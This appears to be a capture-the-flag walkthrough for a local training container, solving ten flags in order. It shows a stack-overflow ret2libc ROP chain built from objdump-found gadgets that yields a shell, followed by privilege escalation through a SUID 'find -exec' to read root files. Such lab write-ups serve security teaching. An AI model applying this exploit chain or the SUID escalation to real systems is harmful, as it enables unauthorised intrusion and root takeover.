# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-beginner -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7602:7602 -p 7702:7702 coreburnd-beginner
```

Port 7602 is `coreburnd` (`HELP`, `ECHO <len>\n<len raw bytes>` --
note there's no `LEAK` on this tier). Port 7702 serves the exact
compiled binary, over plain HTTP.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7602
=== FENWICK SYSTEMS coreburnd (beginner/retlibc build) ===
Recon flag: HLC{c16d68e541}
NX is on this build (no canary, no PIE). Challenge binary: GET /coreburnd on the file port.
Commands: HELP, ECHO <len>\n<len raw bytes>
```

NX is new this tier -- shellcode on the stack no longer executes, so
flags 4+ need a real ret2libc chain instead of the previous tier's
injected shellcode.

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7702/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{3cb7449a71}
```

## Flag 3 -- RIP control checkpoint

Same overflow, same 72-byte offset to the saved return address as the
noob tier (64-byte buffer + 8-byte saved RBP) -- NX doesn't change
where the overflow lands, only what you're allowed to do with it:

```
$ payload = b"A"*72 + (0x0000414141414141).to_bytes(8, "little")
$ send: ECHO 80\n<payload>

echo: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
CHECKPOINT: RIP control confirmed. Flag 3: HLC{dec1b797f6}
```

## Flag 4 through Flag 10 -- ret2libc, then root

With NX on, the exploit has to reuse code already in the binary
instead of injecting new code. The binary is non-PIE, so every address
this chain needs is static and can be read straight out of the
downloaded binary -- no live leak required:

```
$ objdump -d coreburnd | grep -A3 '<pop_rdi_gadget>:'
  4014f4:  5f               pop    %rdi
  4014f5:  c3               ret
$ objdump -d coreburnd | grep '<system@plt>:'
  401080 <system@plt>:
$ objdump -s -j .rodata coreburnd | grep -B1 "2f62696e" # "/bin/sh..." in hex
```

That gives `pop_rdi=0x4014f4`, a free `ret` gadget at `0x4014f5` right
after it (needed purely for 16-byte stack alignment -- `system()` uses
SSE internally and faults on a misaligned stack without it),
`system@plt=0x401080`, and the address of the binary's own pre-built
`"/bin/sh -i <&4 >&4 2>&4"` string inside `.rodata`.

The ROP chain: overwrite the saved return address with `pop_rdi`, then
the shell-command string address (popped into `rdi`), then the
alignment `ret`, then `system@plt` -- called with `rdi` already
pointing at the shell command:

```
$ payload = b"A"*72 + pop_rdi + shell_cmd_addr + ret_gadget + system_plt
$ send: ECHO <len(payload)>\n<payload>

echo: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
/bin/sh: 0: can't access tty; job control turned off
$ cat /opt/run/exploit_confirmed.txt
HLC{6c1f342b25}                                                   # Flag 4

$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{2d919151e0}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #4b:

- coreburnd on this unit was patched for NX after the last incident.
  Canary and PIE are still backlogged.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{77cfa9a155}
```

Same SUID-`find` privesc as the noob tier -- the hardening here only
touched memory protections, not the leftover root-owned SUID binary:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{4de438d496}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{50dbfc0cc1}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 2 of 8. NX finally landed on this
one after the noob-tier incident report. Canary and PIE are still on
the backlog. Someone will fix that before it reaches the field. Someone
always says that.

Flag 9: HLC{c2d740aa2a}

$ find /root -name root.txt -exec cat {} \;
HLC{2bc46be386}                                                   # Flag 10
```
